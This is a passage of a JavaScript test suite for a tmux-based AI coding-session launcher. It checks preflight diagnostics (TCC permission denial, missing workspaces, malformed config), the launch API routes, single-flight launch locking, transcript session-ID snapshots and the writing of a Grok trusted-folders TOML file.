          assert.equal(result.ok, true);
        } finally {
          tmux.probeTccServerHealth = origHealth;
          tmux.probeTccReadable = origReadable;
        }
      });

      it('TCC_PERMISSION_DENIED when NEITHER tmux server can read a protected path, even though this node process can', () => {
        const origHealth = tmux.probeTccServerHealth;
        const origReadable = tmux.probeTccReadable;
        tmux.probeTccServerHealth = () => ({ socket: 'x', running: true, anchorAlive: true, readable: false });
        tmux.probeTccReadable = () => false;
        try {
          const name = freshProtectedProject();
          const result = sessions.preflightSessionLaunch(name);
          assert.equal(result.ok, false);
          assert.equal(result.code, 'TCC_PERMISSION_DENIED');
          assert.equal(result.category, 'filesystem_permission_denied');
          const check = result.checks.find((c) => c.id === 'workspace_readable_by_tmux_server');
          assert.ok(check && check.ok === false);
        } finally {
          tmux.probeTccServerHealth = origHealth;
          tmux.probeTccReadable = origReadable;
        }
      });

      it('R3: ok:true with repairable:true when the TCC server is absent/anchor dead — launchSession\'s own bootstrap must get the chance, not a preflight denial', () => {
        const origHealth = tmux.probeTccServerHealth;
        const origReadable = tmux.probeTccReadable;
        // readable: null -- never attempted, the server/anchor weren't up
        // to attempt it against -- is NOT the same claim as readable:
        // false (attempted and explicitly refused). Only the latter may
        // refuse; createSessionWithTccBootstrap repairs/bootstraps the
        // former itself (#3148, #3130).
        tmux.probeTccServerHealth = () => ({ socket: 'x', running: false, anchorAlive: false, readable: null });
        tmux.probeTccReadable = () => false; // default server can't read it either, right now
        try {
          const name = freshProtectedProject();
          const result = sessions.preflightSessionLaunch(name);
          assert.equal(result.ok, true, 'must never refuse on an unattempted/repairable state');
          const check = result.checks.find((c) => c.id === 'workspace_readable_by_tmux_server');
          assert.ok(check && check.ok === true);
          assert.equal(check.repairable, true);
          assert.equal(check.bootstrapRequired, true);
        } finally {
          tmux.probeTccServerHealth = origHealth;
          tmux.probeTccReadable = origReadable;
        }
      });

      it('never runs the extra tmux-server check for a path outside every protected root', () => {
        const origHealth = tmux.probeTccServerHealth;
        let healthCalls = 0;
        tmux.probeTccServerHealth = () => { healthCalls += 1; return { socket: 'x', running: false, anchorAlive: false, readable: null }; };
        try {
          n += 1;
          const name = `blocking1-unprotected-${n}-${Date.now()}`;
          const dir = path.join(projectsDir, name);
          fs.mkdirSync(dir, { recursive: true });
          store.projects.create({ name, path: dir, engine: 'claude' });
          const result = sessions.preflightSessionLaunch(name);
          assert.equal(result.ok, true);
          assert.equal(healthCalls, 0, 'an ordinary, non-protected path must never pay for the extra server probe');
        } finally {
          tmux.probeTccServerHealth = origHealth;
        }
      });
    });
  });

  describe('GET /api/sessions/:project/preflight (#3202)', () => {
    let server;
    let http;
    let operatorHeaders;
    let projectsDir;
    let enginesModule;
    let origDetectEngine;

    function request(method, urlPath) {
      return new Promise((resolve, reject) => {
        const addr = server.address();
        const headers = operatorHeaders(server);
        const req = http.request({ hostname: '127.0.0.1', port: addr.port, path: urlPath, method, headers }, (res) => {
          const chunks = [];
          res.on('data', (c) => chunks.push(c));
          res.on('end', () => {
            const raw = Buffer.concat(chunks).toString('utf8');
            let parsed;
            try { parsed = JSON.parse(raw); } catch { parsed = raw; }
            resolve({ status: res.statusCode, body: parsed });
          });
        });
        req.on('error', reject);
        req.end();
      });
    }

    before(async () => {
      http = require('node:http');
      ({ operatorHeaders } = require('./_shared-docs-callers'));
      const { createServer } = require('../server');
      enginesModule = require('../lib/engines');
      // Ubuntu CI (check run 137499825988): no real claude/codex CLI on
      // PATH — see the identical note on `describe('preflightSessionLaunch')`.
      origDetectEngine = enginesModule.detectEngine;
      enginesModule.detectEngine = () => ({ available: true, path: '/fake/bin/engine' });
      projectsDir = path.join(store._getBasePath(), 'projects');

      const dir = path.join(projectsDir, 'preflight-route-test');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-route-test', path: dir, engine: 'claude' });

      server = createServer();
      await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    });

    after(async () => {
      enginesModule.detectEngine = origDetectEngine;
      await new Promise((resolve) => server.close(resolve));
    });

    it('returns 200 with the structured preflight payload for a healthy project', async () => {
      const res = await request('GET', '/api/sessions/preflight-route-test/preflight');
      assert.equal(res.status, 200);
      assert.equal(res.body.ok, true);
      assert.equal(res.body.project, 'preflight-route-test');
    });

    it('returns 404 when the project row does not exist', async () => {
      const res = await request('GET', '/api/sessions/no-such-project-at-all/preflight');
      assert.equal(res.status, 404);
      assert.equal(res.body.code, 'NOT_FOUND');
    });

    it('returns 200 with ok:false and a structured diagnostic for an unhealthy project', async () => {
      const dir = path.join(projectsDir, 'preflight-route-unhealthy');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-route-unhealthy', path: dir, engine: 'no-such-engine-anywhere' });
      const res = await request('GET', '/api/sessions/preflight-route-unhealthy/preflight');
      assert.equal(res.status, 200);
      assert.equal(res.body.ok, false);
      assert.equal(res.body.code, 'ENGINE_BINARY_MISSING');
      assert.equal(res.body.canEditProperties, true);
    });
  });

  describe('POST /api/sessions/:project diagnostic enrichment (#3202)', () => {
    let server;
    let http;
    let operatorHeaders;
    let projectsDir;
    let enginesModule;
    let origDetectEngine;

    function request(method, urlPath, body) {
      return new Promise((resolve, reject) => {
        const addr = server.address();
        const bodyStr = body !== undefined ? JSON.stringify(body) : null;
        const headers = { 'Content-Type': 'application/json', ...operatorHeaders(server) };
        if (bodyStr !== null) headers['Content-Length'] = Buffer.byteLength(bodyStr);
        const req = http.request({ hostname: '127.0.0.1', port: addr.port, path: urlPath, method, headers }, (res) => {
          const chunks = [];
          res.on('data', (c) => chunks.push(c));
          res.on('end', () => {
            const raw = Buffer.concat(chunks).toString('utf8');
            let parsed;
            try { parsed = JSON.parse(raw); } catch { parsed = raw; }
            resolve({ status: res.statusCode, body: parsed });
          });
        });
        req.on('error', reject);
        if (bodyStr !== null) req.write(bodyStr);
        req.end();
      });
    }

    before(async () => {
      http = require('node:http');
      ({ operatorHeaders } = require('./_shared-docs-callers'));
      const { createServer } = require('../server');
      enginesModule = require('../lib/engines');
      // Ubuntu CI (check run 137499825988): no real claude/codex CLI on
      // PATH — see the identical note on `describe('preflightSessionLaunch')`.
      // Needed here specifically for the malformed-config test below, whose
      // check sits after the engine checks in preflightSessionLaunch's own
      // order.
      origDetectEngine = enginesModule.detectEngine;
      enginesModule.detectEngine = () => ({ available: true, path: '/fake/bin/engine' });
      projectsDir = path.join(store._getBasePath(), 'projects');
      server = createServer();
      await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    });

    after(async () => {
      enginesModule.detectEngine = origDetectEngine;
      await new Promise((resolve) => server.close(resolve));
    });

    it('a launch against an unregistered project still returns the plain 404 (no diagnostic — this happens before launchSession runs)', async () => {
      const res = await request('POST', '/api/sessions/no-such-project-at-all');
      assert.equal(res.status, 404);
      assert.equal(res.body.code, 'NOT_FOUND');
      assert.equal(res.body.diagnostic, undefined);
    });

    it('a launch whose configured engine has no profile attaches a structured ENGINE_BINARY_MISSING diagnostic', async () => {
      const dir = path.join(projectsDir, 'preflight-launch-bad-engine');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-launch-bad-engine', path: dir, engine: 'no-such-engine-anywhere' });
      const res = await request('POST', '/api/sessions/preflight-launch-bad-engine');
      assert.equal(res.body.diagnostic.code, 'ENGINE_BINARY_MISSING');
      assert.equal(res.body.diagnostic.category, 'engine_binary_missing');
      assert.equal(res.body.canEditProperties, true);
      assert.ok(res.body.remediation);
    });

    // PRR-A R1 BLOCKING 3 (#3202): the non-mutating preflight gate now runs
    // in this route BEFORE launchSession is ever called, so a condition
    // launchSession itself only warns about (a missing/unreadable path —
    // #2401's pathHealthWarning, deliberately lenient for launchSession's
    // own direct callers) instead refuses HERE, structurally — not just
    // wired through launchSession's own enrichment. These three no longer
    // need a real engine CLI/tmux to reach, unlike the comment this block
    // used to carry: the gate catches them before any of that runs.
    it('a launch against a missing workspace path refuses with 404 WORKSPACE_MISSING, never reaching launchSession', async () => {
      const dir = path.join(projectsDir, 'preflight-launch-missing-path');
      store.projects.create({ name: 'preflight-launch-missing-path', path: dir, engine: 'claude' });
      const res = await request('POST', '/api/sessions/preflight-launch-missing-path');
      assert.equal(res.status, 404);
      assert.equal(res.body.code, 'WORKSPACE_MISSING');
      assert.equal(res.body.diagnostic.category, 'workspace_missing');
      assert.equal(store.sessions.getActive(store.projects.getByName('preflight-launch-missing-path').id), null,
        'nothing was launched');
    });

    it('a launch against an unreadable workspace path refuses with 403 TCC_PERMISSION_DENIED, never reaching launchSession', async () => {
      if (process.getuid && process.getuid() === 0) return; // chmod 0 doesn't block root
      const dir = path.join(projectsDir, 'preflight-launch-blocked');
      fs.mkdirSync(dir, { recursive: true });
      store.projects.create({ name: 'preflight-launch-blocked', path: dir, engine: 'claude' });
      fs.chmodSync(dir, 0o000);
      try {
        const res = await request('POST', '/api/sessions/preflight-launch-blocked');
        assert.equal(res.status, 403);
        assert.equal(res.body.code, 'TCC_PERMISSION_DENIED');
        assert.equal(res.body.diagnostic.category, 'filesystem_permission_denied');
      } finally {
        fs.chmodSync(dir, 0o755);
      }
    });

    it('a launch with a malformed project.json refuses with 409 ENGINE_CONFIG_INVALID, never reaching launchSession', async () => {
      const dir = path.join(projectsDir, 'preflight-launch-malformed-config');
      fs.mkdirSync(path.join(dir, '.tangleclaw'), { recursive: true });
      fs.writeFileSync(path.join(dir, '.tangleclaw', 'project.json'), '{ not valid json');
      store.projects.create({ name: 'preflight-launch-malformed-config', path: dir, engine: 'claude' });
      const res = await request('POST', '/api/sessions/preflight-launch-malformed-config');
      assert.equal(res.status, 409);
      assert.equal(res.body.code, 'ENGINE_CONFIG_INVALID');
      assert.equal(res.body.diagnostic.category, 'engine_auth_or_config_invalid');
    });

    it('R3: a TCC-protected workspace with an absent/dead-anchor tmux server reaches launchSession, never a route-level 403 (PRR-A R2 BLOCKING)', async () => {
      const sessionsLib = require('../lib/sessions');
      const tmuxLib = require('../lib/tmux');
      const origHomedir = os.homedir;
      const origHealth = tmuxLib.probeTccServerHealth;
      const origReadable = tmuxLib.probeTccReadable;
      const origLaunch = sessionsLib.launchSession;
      let launchSessionCalled = false;
      os.homedir = () => projectsDir;
      tmuxLib.probeTccServerHealth = () => ({ socket: 'x', running: false, anchorAlive: false, readable: null });
      tmuxLib.probeTccReadable = () => false; // default server can't read it right now either
      sessionsLib.launchSession = (name, opts) => {
        launchSessionCalled = true;
        // Stubbed: the real createSessionWithTccBootstrap/Terminal.app
        // bootstrap path is exercised and tested elsewhere (lib/tmux.js's
        // own suite) — this test's only claim is that the ROUTE reaches
        // this function at all for this scenario, not what it then does.
        return { session: null, primePrompt: null, ttydUrl: null, error: 'stubbed for this test' };
      };
      try {
        const dir = path.join(projectsDir, 'Documents', 'protected-repairable-route');
        fs.mkdirSync(dir, { recursive: true });
        store.projects.create({ name: 'protected-repairable-route', path: dir, engine: 'claude' });
        const res = await request('POST', '/api/sessions/protected-repairable-route');
        assert.equal(launchSessionCalled, true, 'the route must reach launchSession — a bootstrap-repairable state must never be refused with a route-level 403');
        assert.notEqual(res.status, 403);
      } finally {
        os.homedir = origHomedir;
        tmuxLib.probeTccServerHealth = origHealth;
        tmuxLib.probeTccReadable = origReadable;
        sessionsLib.launchSession = origLaunch;
      }
    });

    it('R4: a TCC-protected workspace with the server up+anchored but EXPLICITLY denied also reaches launchSession, never a route-level 403 (PRR-A R2 BLOCKING — createSessionWithTccBootstrap can still evict a stale server and re-bootstrap)', async () => {
      const sessionsLib = require('../lib/sessions');
      const tmuxLib = require('../lib/tmux');
      const origHomedir = os.homedir;
      const origHealth = tmuxLib.probeTccServerHealth;
      const origReadable = tmuxLib.probeTccReadable;
      const origLaunch = sessionsLib.launchSession;
      let launchSessionCalled = false;
      os.homedir = () => projectsDir;
      // Up, anchored, and EXPLICITLY denied — the case R3 itself still
      // classified as TCC_PERMISSION_DENIED for preflight's own purposes.
      // createSessionWithTccBootstrap's own stale-anchor-eviction + fresh
      // Terminal.app rebootstrap step (lib/tmux.js ~1418-1438) still runs
      // for exactly this combination, so the route must not preempt it.
      tmuxLib.probeTccServerHealth = () => ({ socket: 'x', running: true, anchorAlive: true, readable: false });
      tmuxLib.probeTccReadable = () => false; // default server can't read it either
      sessionsLib.launchSession = (name, opts) => {
        launchSessionCalled = true;
        return { session: null, primePrompt: null, ttydUrl: null, error: 'stubbed for this test' };
      };
      try {
        const dir = path.join(projectsDir, 'Documents', 'protected-genuinely-denied-route');
        fs.mkdirSync(dir, { recursive: true });
        store.projects.create({ name: 'protected-genuinely-denied-route', path: dir, engine: 'claude' });
        const res = await request('POST', '/api/sessions/protected-genuinely-denied-route');
        assert.equal(launchSessionCalled, true, 'the route must reach launchSession — createSessionWithTccBootstrap\'s own eviction/rebootstrap step must get the chance even here');
        assert.notEqual(res.status, 403);
      } finally {
        os.homedir = origHomedir;
        tmuxLib.probeTccServerHealth = origHealth;
        tmuxLib.probeTccReadable = origReadable;
        sessionsLib.launchSession = origLaunch;
      }
    });
  });
});

describe('POST /api/sessions/:project { async: true } holds its single-flight claim through a WebUI continuation (#3216 R4)', () => {
  let server;
  let http;
  let operatorHeaders;
  let sessionsLib;
  let base;

  function request(method, urlPath, body) {
    return new Promise((resolve, reject) => {
      const addr = server.address();
      const bodyStr = body !== undefined ? JSON.stringify(body) : null;
      const headers = { 'Content-Type': 'application/json', ...operatorHeaders(server) };
      if (bodyStr !== null) headers['Content-Length'] = Buffer.byteLength(bodyStr);
      const req = http.request({ hostname: '127.0.0.1', port: addr.port, path: urlPath, method, headers }, (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const raw = Buffer.concat(chunks).toString('utf8');
          let parsed;
          try { parsed = JSON.parse(raw); } catch { parsed = raw; }
          resolve({ status: res.statusCode, body: parsed });
        });
      });
      req.on('error', reject);
      if (bodyStr !== null) req.write(bodyStr);
      req.end();
    });
  }

  before(async () => {
    // #3216 R4: each top-level describe in this file owns its own store
    // lifecycle (`describe('stored launch blockers...')`'s own identical
    // before/after is the established convention) — `describe('sessions',
    // ...)`'s own `after()` already closed the store this one inherited by
    // the time a LATER top-level block runs.
    base = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-webui-single-flight-'));
    store._setBasePath(base);
    store.init();
    http = require('node:http');
    ({ operatorHeaders } = require('./_shared-docs-callers'));
    const { createServer } = require('../server');
    sessionsLib = require('../lib/sessions');
    server = createServer();
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  });

  after(async () => {
    await new Promise((resolve) => server.close(resolve));
    try { store.close(); } catch { /* already closed */ }
    fs.rmSync(base, { recursive: true, force: true });
  });

  it('a second async launch for the same project, issued while the first\'s launchWebuiSession continuation is still pending, is refused 409', async () => {
    const conn = store.openclawConnections.create({
      name: 'webui-single-flight-conn', host: '192.0.2.50', sshUser: 'user', sshKeyPath: '/tmp/key',
      auditSecret: 'webui-single-flight-secret', defaultMode: 'webui', availableAsEngine: true
    });
    const dir = path.join(store._getBasePath(), 'projects', 'webui-single-flight-proj');
    fs.mkdirSync(dir, { recursive: true });
    store.projects.create({ name: 'webui-single-flight-proj', path: dir, engine: `openclaw:${conn.id}` });
    // launchSession's own `engines.resolveProfile`/availability check runs
    // before the webui branch -- stubbed the same way
    // `describe('POST /api/sessions/:project diagnostic enrichment')`
    // already does for an ordinary engine, so this never needs a real
    // openclaw-cli binary on PATH.
    const enginesModule = require('../lib/engines');
    const origDetectEngine = enginesModule.detectEngine;
    enginesModule.detectEngine = () => ({ available: true, path: '/fake/bin/openclaw-cli' });
    const origLaunchWebuiSession = sessionsLib.launchWebuiSession;
    let resolveWebui = null;
    sessionsLib.launchWebuiSession = () => new Promise((resolve) => { resolveWebui = resolve; });
    try {
      const first = await request('POST', '/api/sessions/webui-single-flight-proj', { async: true });
      assert.equal(first.status, 202);
      // Poll for the stub's OWN invocation (resolveWebui captured) rather
      // than a fixed tick count -- launchSession's webui branch returns
      // long before any tmux work, but the exact number of event-loop
      // phases between this HTTP response settling and the deferred
      // setImmediate actually running is not something to hardcode.
      const deadline = Date.now() + 5000;
      while (!resolveWebui && Date.now() < deadline) {
        await new Promise((resolve) => setImmediate(resolve));
      }
      assert.ok(resolveWebui, 'launchWebuiSession was called -- the deferred launch reached the webui branch');
      const second = await request('POST', '/api/sessions/webui-single-flight-proj', { async: true });
      assert.equal(second.status, 409, JSON.stringify(second.body));
      assert.equal(second.body.code, 'ALREADY_STARTING');
    } finally {
      if (resolveWebui) {
        resolveWebui({ error: null, session: { id: 999999, engineId: `openclaw:${conn.id}`, startedAt: new Date().toISOString() } });
      }
      sessionsLib.launchWebuiSession = origLaunchWebuiSession;
      enginesModule.detectEngine = origDetectEngine;
      // Flush the (now-resolved) continuation so it does not leak into
      // a later test as an unawaited background promise.
      await new Promise((resolve) => setImmediate(resolve));
    }
  });
});

describe('#3216 R5: snapshotExistingSessionIdsAsync matches the sync version exactly (PRR-A\'s own finding — the encoded transcript directory is not injective)', () => {
  const profileReconciler = require('../lib/profile-reconciler');
  let claudeHome;

  beforeEach(() => {
    claudeHome = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-r5-claude-home-'));
  });

  afterEach(() => {
    fs.rmSync(claudeHome, { recursive: true, force: true });
  });

  it('absent: no history at all for this project — both resolve an empty set', async () => {
    const projectPath = '/Users/jasonvaughan/never-launched-anywhere';
    const syncResult = profileReconciler.snapshotExistingSessionIds(projectPath, 'claude', { claudeHome });
    const asyncResult = await profileReconciler.snapshotExistingSessionIdsAsync(projectPath, 'claude', { claudeHome });
    assert.deepEqual([...syncResult], []);
    assert.deepEqual([...asyncResult], []);
  });

  it('colliding: the project\'s own encoded directory also holds a DIFFERENT project\'s session (a different cwd) — only the real match is included, by either version', async () => {
    const projectPath = '/Users/jasonvaughan/colliding-project';
    const dir = path.join(claudeHome, 'projects', projectPath.replace(/[/.]/g, '-'));
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'session-mine.jsonl'), `${JSON.stringify({ cwd: projectPath })}\n`);
    fs.writeFileSync(path.join(dir, 'session-other.jsonl'), `${JSON.stringify({ cwd: '/Users/jasonvaughan/a-different-real-path' })}\n`);
    const syncResult = profileReconciler.snapshotExistingSessionIds(projectPath, 'claude', { claudeHome });
    const asyncResult = await profileReconciler.snapshotExistingSessionIdsAsync(projectPath, 'claude', { claudeHome });
    assert.deepEqual([...syncResult], ['session-mine']);
    assert.deepEqual([...asyncResult], ['session-mine']);
  });

  it('alternate/split: this project\'s own real history is split between its expected encoded directory and a totally differently-named one (e.g. an older Claude Code encoding scheme) — BOTH ids are found, by either version', async () => {
    const projectPath = '/Users/jasonvaughan/split-history-project';
    const expectedDir = path.join(claudeHome, 'projects', projectPath.replace(/[/.]/g, '-'));
    fs.mkdirSync(expectedDir, { recursive: true });
    fs.writeFileSync(path.join(expectedDir, 'session-A.jsonl'), `${JSON.stringify({ cwd: projectPath })}\n`);
    const altDir = path.join(claudeHome, 'projects', 'totally-unrelated-old-encoding');
    fs.mkdirSync(altDir, { recursive: true });
    fs.writeFileSync(path.join(altDir, 'session-B.jsonl'), `${JSON.stringify({ cwd: projectPath })}\n`);
    const syncResult = profileReconciler.snapshotExistingSessionIds(projectPath, 'claude', { claudeHome });
    const asyncResult = await profileReconciler.snapshotExistingSessionIdsAsync(projectPath, 'claude', { claudeHome });
    assert.deepEqual([...syncResult].sort(), ['session-A', 'session-B']);
    assert.deepEqual([...asyncResult].sort(), ['session-A', 'session-B']);
  });
});

describe('_ensureGrokFolderTrust (#3373)', () => {
  let sessions;
  let tmpDir;

  before(() => {
    sessions = require('../lib/sessions');
  });

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'tc-grok-trust-'));
  });

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  });

  function tomlPath() {
    return path.join(tmpDir, '.grok', 'trusted_folders.toml');
  }

  it('creates ~/.grok/trusted_folders.toml with the project\'s own table when none exists yet', () => {
    const written = sessions._ensureGrokFolderTrust('/repo/p1', { homedir: () => tmpDir });
    assert.equal(written, true);
    const content = fs.readFileSync(tomlPath(), 'utf8');
    assert.match(content, /\[folders\."\/repo\/p1"\]/);
    assert.match(content, /trusted = true/);
  });

  it('appends a second project\'s table, preserving the first\'s exactly', () => {
    sessions._ensureGrokFolderTrust('/repo/p1', { homedir: () => tmpDir });
    const written = sessions._ensureGrokFolderTrust('/repo/p2', { homedir: () => tmpDir });
    assert.equal(written, true);
    const content = fs.readFileSync(tomlPath(), 'utf8');
    assert.match(content, /\[folders\."\/repo\/p1"\][^[]*trusted = true/);
    assert.match(content, /\[folders\."\/repo\/p2"\][^[]*trusted = true/);
  });

  it('is a no-op (returns false, writes nothing new) when the project is already trusted', () => {
    sessions._ensureGrokFolderTrust('/repo/p1', { homedir: () => tmpDir });
    const before = fs.readFileSync(tomlPath(), 'utf8');
    const written = sessions._ensureGrokFolderTrust('/repo/p1', { homedir: () => tmpDir });
    assert.equal(written, false);
    const after = fs.readFileSync(tomlPath(), 'utf8');
    assert.equal(after, before);
    assert.equal((after.match(/\/repo\/p1/g) || []).length, 1, 'never a duplicate table for the same project');
  });

  it('escapes a double quote and a backslash in the project path so the TOML key stays well-formed', () => {
    sessions._ensureGrokFolderTrust('/repo/weird"path\\here', { homedir: () => tmpDir });
    const content = fs.readFileSync(tomlPath(), 'utf8');
    assert.match(content, /\[folders\."\/repo\/weird\\"path\\\\here"\]/);
  });

  it('never throws, and returns false, when the dependency it is given throws (e.g. an unreadable home directory)', () => {
    assert.doesNotThrow(() => {
      const written = sessions._ensureGrokFolderTrust('/repo/p1', { homedir: () => { throw new Error('boom'); } });
      assert.equal(written, false);
    });
  });

  it('never throws, and returns false, when writeFile itself fails', () => {
    const written = sessions._ensureGrokFolderTrust('/repo/p1', {
      homedir: () => tmpDir,
      writeFile: () => { throw new Error('disk full'); }
    });
    assert.equal(written, false);
    assert.ok(!fs.existsSync(tomlPath()), 'a failed write must not leave a partial file behind');
  });
});
